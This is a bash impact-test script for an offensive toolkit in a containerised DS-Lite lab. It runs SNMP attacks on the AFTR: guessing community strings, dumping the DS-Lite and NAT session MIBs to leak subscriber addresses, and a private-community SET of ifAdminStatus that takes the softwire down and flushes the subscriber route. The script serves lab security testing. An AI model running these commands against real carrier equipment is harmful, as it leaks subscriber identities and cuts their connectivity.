#!/usr/bin/env bash
# ptjanus6 DS-Lite MANAGEMENT-PLANE impact test (SNMP / transition MIBs).
#
# Stands up an SNMP agent ON THE AFTR (labs/dslite/snmp/aftr_snmp_agent.py, IPv6/UDP 161) that
# serves, FROM THE AFTR'S LIVE KERNEL STATE (ip -6 tunnel show + conntrack), the DS-Lite MIB
# (RFC 7870 dsliteMIBObjects 1.3.6.1.2.1.240.1) and the NAT session table (RFC 4008
# 1.3.6.1.2.1.123.1.9), plus a writable ifAdminStatus wired to the real softwire netdev.
# Then it fires the three ptjanus6 SNMP modules from the attacker node and asserts REAL impact:
#   recon      -> which communities answer + the sysDescr;
#   enum       -> the dumped MIB rows contain the ACTUAL addresses/ports of a flow we generate;
#   set-abuse  -> private SET is ACCEPTED and really drops the softwire (dependent ping fails),
#                 while the public (read-only) SET is REFUSED.
#
# Uses the SAME real DS-Lite datapath as impact.sh (kernel ipip6 + CGN NAT44). Independent of
# ptjanus6 on the agent side (the responder does NOT import ptjanus6).
#
# Usage (after `sudo clab deploy -t dslite.clab.yml`):  sudo bash impact_snmp.sh
set -uo pipefail

LAB=ptjanus6-dslite
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

# DS-Lite addressing (mirrors dslite.clab.yml)
AFTR_V6=2001:db8:a::1          # AFTR = SNMP agent
B4_V6=2001:db8:a::2            # victim B4 softwire endpoint (leaks as the subscriber's outer v6)
INNER_SRC=192.168.1.100        # customer private IPv4 behind the B4
SERVER_V4=203.0.113.1          # IPv4 server past the AFTR's v4 uplink
CGN_V4=203.0.113.254           # AFTR's public (masqueraded) uplink address
FLOW_SPORT=47123               # a distinctive inner port we can look for in the leaked rows

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# Restore the softwire datapath on the AFTR. NOTE: `ip link set aftr0 down` (what the SET does)
# not only stops the netdev, it also FLUSHES the connected/static route 192.168.1.0/24 dev aftr0
# (the kernel drops device routes when the device goes down), and `up` alone does NOT bring the
# route back - so a full restore must re-add it. This is why the SET DoS is deeper than just the
# interface flag, and why re-runs need this helper.
restore_softwire(){ onsh aftr "ip link set aftr0 up; ip route replace 192.168.1.0/24 dev aftr0"; }

echo "== facts =="
AFTR_MAC=$(on aftr cat /sys/class/net/eth1/address | tr -d '\r')
echo "  AFTR/SNMP-agent ${AFTR_V6} (mac ${AFTR_MAC})  B4 ${B4_V6}  inner-src ${INNER_SRC}  server ${SERVER_V4}  CGN ${CGN_V4}"
on aftr ip -6 tunnel show aftr0 | sed 's/^/    softwire: /'

# ---------------------------------------------------------------- start the SNMP agent on the AFTR
echo "== start management-plane SNMP agent on the AFTR (serves live conntrack/softwire state) =="
onsh aftr "pkill -f aftr_snmp_agent.py 2>/dev/null; true"
# ifAdminStatus ifIndex 2 is wired to the real softwire netdev aftr0 (SET down => ping dies).
onbg aftr python3 /opt/lab/snmp/aftr_snmp_agent.py --admin-ifindex 2 --admin-if aftr0 --verbose
sleep 1.5
if onsh aftr "ss -lun 2>/dev/null | grep -q ':161' || netstat -lun 2>/dev/null | grep -q ':161'"; then
  ok "SNMP agent is listening on [::]:161 on the AFTR"
else
  echo "  (note: could not confirm listener via ss/netstat; continuing - recon will prove reachability)"
fi

# ---------------------------------------------------------------- 0. generate REAL subscriber state
# Drive a genuine B4->server softwire flow so conntrack holds a REAL binding the agent will serve.
echo "== generate real state: B4 -> server softwire flow (inner ${INNER_SRC}:${FLOW_SPORT} -> ${SERVER_V4}) =="
restore_softwire   # guarantee a clean datapath (a prior SET DoS may have left it down + route-flushed)
onsh aftr "conntrack -F 2>/dev/null"
# A UDP flow with a known inner source port, plus some ICMP, so conntrack has concrete bindings.
on b4 python3 -c "
from scapy.layers.inet import IP, UDP
from scapy.layers.dns import DNS, DNSQR
from scapy.sendrecv import send
send(IP(src='${INNER_SRC}', dst='${SERVER_V4}')/UDP(sport=${FLOW_SPORT}, dport=53)/DNS(rd=1, qd=DNSQR(qname='leak.example.com')), verbose=0)
" >/dev/null 2>&1
on b4 ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" >/dev/null 2>&1
sleep 1
echo "  AFTR conntrack now holds:"
onsh aftr "conntrack -L 2>/dev/null | grep -E 'src=${INNER_SRC}' | sed 's/^/    ct: /'"
CT_HAVE=$(onsh aftr "conntrack -L 2>/dev/null | grep -c 'src=${INNER_SRC}' | head -1")
if [ "${CT_HAVE:-0}" -ge 1 ]; then
  ok "real CGN NAT binding(s) present for the subscriber flow (${CT_HAVE} entr(ies))"
else no "no conntrack binding generated - cannot prove a live leak"; fi

# ---------------------------------------------------------------- 1. RECON (agent + community discovery)
echo "== snmp-recon: discover the agent and which communities answer =="
on attacker $PT snmp snmp-recon -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --agent "$AFTR_V6" --agent-mac "$AFTR_MAC" \
   --communities "public,private,cable,cisco" --timeout 4 >/tmp/snmp-recon.log 2>&1
sed 's/^/    /' /tmp/snmp-recon.log
# Match the FINDING line only (`community=<x>`), never the description/remediation prose,
# which always mentions public/private. Strip ANSI first.
RECON=$(sed 's/\x1b\[[0-9;]*m//g' /tmp/snmp-recon.log)
echo "$RECON" | grep -qE 'community=public'  && PUB_OK=1 || PUB_OK=0
echo "$RECON" | grep -qE 'community=private' && PRV_OK=1 || PRV_OK=0
echo "$RECON" | grep -qE 'community=(cable|cisco)' && BAD_SEEN=1 || BAD_SEEN=0
if [ "$PUB_OK" -eq 1 ]; then
  ok "[attacker-observable] recon found the agent; the 'public' community answered (sysDescr came back to the attacker)"
else no "recon did not report the 'public' community answering"; fi
if [ "$PRV_OK" -eq 1 ]; then
  ok "[attacker-observable] recon also found the 'private' community answering (write community reachable)"
else no "recon did not report 'private' answering"; fi
if [ "$BAD_SEEN" -eq 0 ]; then
  ok "[attacker-observable] non-existent communities (cable/cisco) were correctly silent (no response)"
else echo "  (note: a bogus community appeared in a finding - check agent community handling)"; fi

# ---------------------------------------------------------------- 2. ENUM (dump the subscriber map)
echo "== snmp-transition-enum --community public: walk DS-Lite MIB + NAT session table =="
# Refresh the distinctive flow so the binding is certainly live when the agent reads conntrack
# for this walk (recon ran in between; UDP bindings age out).
on b4 python3 -c "
from scapy.layers.inet import IP, UDP
from scapy.layers.dns import DNS, DNSQR
from scapy.sendrecv import send
send(IP(src='${INNER_SRC}', dst='${SERVER_V4}')/UDP(sport=${FLOW_SPORT}, dport=53)/DNS(rd=1, qd=DNSQR(qname='leak.example.com')), verbose=0)
" >/dev/null 2>&1
on b4 ping -c1 -W2 -I "$INNER_SRC" "$SERVER_V4" >/dev/null 2>&1
sleep 0.5
on attacker $PT snmp snmp-transition-enum -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --agent "$AFTR_V6" --agent-mac "$AFTR_MAC" \
   --community public --mib both --max-rows 50 --timeout 4 >/tmp/snmp-enum.log 2>&1
sed 's/^/    /' /tmp/snmp-enum.log
ENUM=$(sed 's/\x1b\[[0-9;]*m//g' /tmp/snmp-enum.log)
# ASSERT the dumped rows carry the ACTUAL addresses/ports of the flow we generated. The agent's
# GETBULK reply comes back to the attacker, so every leaked row below is ATTACKER-OBSERVABLE.
assert_in(){ if echo "$ENUM" | grep -qF "$1"; then ok "[attacker-observable] leaked row contains the real $2 ($1)";
             else no "leaked rows do NOT contain the real $2 ($1)"; fi; }
assert_in "$INNER_SRC"   "subscriber inner IPv4"
assert_in "$FLOW_SPORT"  "subscriber inner source port"
assert_in "$CGN_V4"      "CGN public (NAT44) address"
assert_in "$SERVER_V4"   "flow destination"
assert_in "$B4_V6"       "B4 softwire outer IPv6 (subscriber identity)"
# Confirm both MIB subtrees were actually walked (dslite 240.1.* and nat 123.1.9.*).
echo "$ENUM" | grep -q "1.3.6.1.2.1.240.1"   && ok "DS-Lite MIB subtree 1.3.6.1.2.1.240.1.* was dumped" \
                                             || no "DS-Lite MIB subtree not present in dump"
echo "$ENUM" | grep -q "1.3.6.1.2.1.123.1.9" && ok "NAT session table 1.3.6.1.2.1.123.1.9.* was dumped" \
                                             || no "NAT session table not present in dump"

# ---------------------------------------------------------------- 3. SET-ABUSE (tamper + real DoS)
echo "== snmp-set-abuse: flip the writable ifAdminStatus; confirm from BOTH vantages =="
# Helper: read ifAdminStatus.2 back the way a FIELD ATTACKER would - a GETBULK (via enum's
# --base-oid) of the ifAdminStatus column, whose reply the attacker receives. This makes the
# operational effect ATTACKER-OBSERVABLE, not just lab-instrumented.
read_adminstatus_as_attacker(){  # -> prints the served ifAdminStatus.2 value (1 up / 2 down)
  on attacker $PT snmp snmp-transition-enum -i eth1 --attack --i-am-authorized \
     --target "$AFTR_V6" --agent "$AFTR_V6" --agent-mac "$AFTR_MAC" \
     --community public --base-oid "1.3.6.1.2.1.2.2.1.7" --max-rows 5 --timeout 4 2>/dev/null \
   | sed 's/\x1b\[[0-9;]*m//g' \
   | sed -n 's/.*1\.3\.6\.1\.2\.1\.2\.2\.1\.7\.2 = \([0-9][0-9]*\).*/\1/p' | head -1
}

# Pre-SET: ATTACKER reads the served ifAdminStatus (should be 1 = up).
PRE_ADMIN=$(read_adminstatus_as_attacker)
echo "  [attacker-observable] pre-SET ifAdminStatus.2 read back by the attacker: ${PRE_ADMIN:-?} (1=up)"
# Pre-SET: LAB checks the victim-side datapath works right now (both sides visible).
PRE_LINK=$(onsh aftr "ip link show aftr0 | head -1")
PRE_PING=$(on b4 ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
echo "  [lab-instrumented] pre-SET aftr0=${PRE_LINK#*: } ; B4->server ping ${PRE_PING:-0}/2"

echo "  -- (a) private community: SET ifAdminStatus.2 = 2 (down) --"
on attacker $PT snmp snmp-set-abuse -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --agent "$AFTR_V6" --agent-mac "$AFTR_MAC" \
   --community private --oid "1.3.6.1.2.1.2.2.1.7.2" --value 2 --vtype int --timeout 4 \
   >/tmp/snmp-set-priv.log 2>&1
sed 's/^/    /' /tmp/snmp-set-priv.log
# (i) ATTACKER-OBSERVABLE: the agent's SET response carries error-status 0 (RFC 3416 acceptance).
if grep -qiE 'accepted|error-?status 0|noError|"accepted": *true|accepted=True' /tmp/snmp-set-priv.log; then
  ok "[attacker-observable] private-community SET was ACCEPTED (agent returned error-status 0)"
else no "private-community SET was not reported accepted"; fi

sleep 1
# (ii) ATTACKER-OBSERVABLE: a follow-up read the attacker performs shows the served value flipped.
POST_ADMIN=$(read_adminstatus_as_attacker)
echo "  [attacker-observable] post-SET ifAdminStatus.2 read back by the attacker: ${POST_ADMIN:-?} (2=down)"
if [ "${PRE_ADMIN:-1}" = "1" ] && [ "${POST_ADMIN:-0}" = "2" ]; then
  ok "[attacker-observable] the attacker's own follow-up read confirms the object changed 1->2 (served state tampered)"
else no "attacker follow-up read did not confirm ifAdminStatus flip (pre=${PRE_ADMIN:-?} post=${POST_ADMIN:-?})"; fi

# (iii) LAB-INSTRUMENTED (both sides visible): the mapped netdev is really admin-down and a
# dependent victim ping now fails. A FIELD attacker could not see the ping; their confirmation
# of the operational effect is the follow-up read in (ii) above.
POST_LINK=$(onsh aftr "ip link show aftr0 | head -1")
POST_PING=$(on b4 ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
if echo "$POST_LINK" | grep -qE '<[^>]*\bUP\b[^>]*>'; then ADMIN_DOWN=0; else ADMIN_DOWN=1; fi
echo "  [lab-instrumented] post-SET aftr0=${POST_LINK#*: } ; B4->server ping ${POST_PING:-0}/2"
if [ "${PRE_PING:-0}" -ge 1 ] && [ "${POST_PING:-0}" -eq 0 ] && [ "$ADMIN_DOWN" -eq 1 ]; then
  ok "[lab-instrumented] victim side confirms real DoS: aftr0 admin-DOWN and the dependent ping dropped ${PRE_PING}/2 -> ${POST_PING}/2"
elif [ "$ADMIN_DOWN" -eq 1 ]; then
  no "[lab-instrumented] aftr0 is admin-down but the ping delta was not clean (pre=${PRE_PING:-0} post=${POST_PING:-0})"
else
  no "[lab-instrumented] SET did not drive the interface down"
fi
echo "  [note] the SET's real effect goes one layer deeper than the flag: driving aftr0 down also"
echo "         FLUSHED the kernel route 192.168.1.0/24 dev aftr0 (the subscriber return path), so"
echo "         even a later 'link up' alone does not heal the datapath - a full restore re-adds the route."

echo "  -- (b) public (read-only) community: SET must be REFUSED --"
# Fully restore the softwire first (link UP *and* re-add the route the down flushed) so this
# sub-test is clean and leaves the lab usable.
restore_softwire; sleep 0.5
on attacker $PT snmp snmp-set-abuse -i eth1 --attack --i-am-authorized \
   --target "$AFTR_V6" --agent "$AFTR_V6" --agent-mac "$AFTR_MAC" \
   --community public --oid "1.3.6.1.2.1.2.2.1.7.2" --value 2 --vtype int --timeout 4 \
   >/tmp/snmp-set-pub.log 2>&1
sed 's/^/    /' /tmp/snmp-set-pub.log
if grep -qiE 'refused|notWritable|error-?status 17|"accepted": *false|accepted=False|error-?status [1-9]' /tmp/snmp-set-pub.log; then
  ok "[attacker-observable] public (read-only) SET was REFUSED (agent returned non-zero error-status)"
else no "public SET was not reported as refused"; fi
# ATTACKER-OBSERVABLE: a follow-up read shows the object did NOT change from the refused write.
REF_ADMIN=$(read_adminstatus_as_attacker)
echo "  [attacker-observable] after refused public SET, attacker re-reads ifAdminStatus.2 = ${REF_ADMIN:-?} (1=up, unchanged)"
if [ "${REF_ADMIN:-0}" = "1" ]; then
  ok "[attacker-observable] the refused write left the object unchanged (RO/RW split is real)"
else echo "  (note: readback=${REF_ADMIN:-?}; link-up restore may need a moment)"; fi
# LAB-INSTRUMENTED: the victim-side datapath is intact after the refusal.
REF_PING=$(on b4 ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
echo "  [lab-instrumented] after refused public SET: B4->server ping ${REF_PING:-0}/2"

# ---------------------------------------------------------------- cleanup the agent
onsh aftr "pkill -f aftr_snmp_agent.py 2>/dev/null; true"; restore_softwire

echo ""
echo "==================== DS-LITE SNMP IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
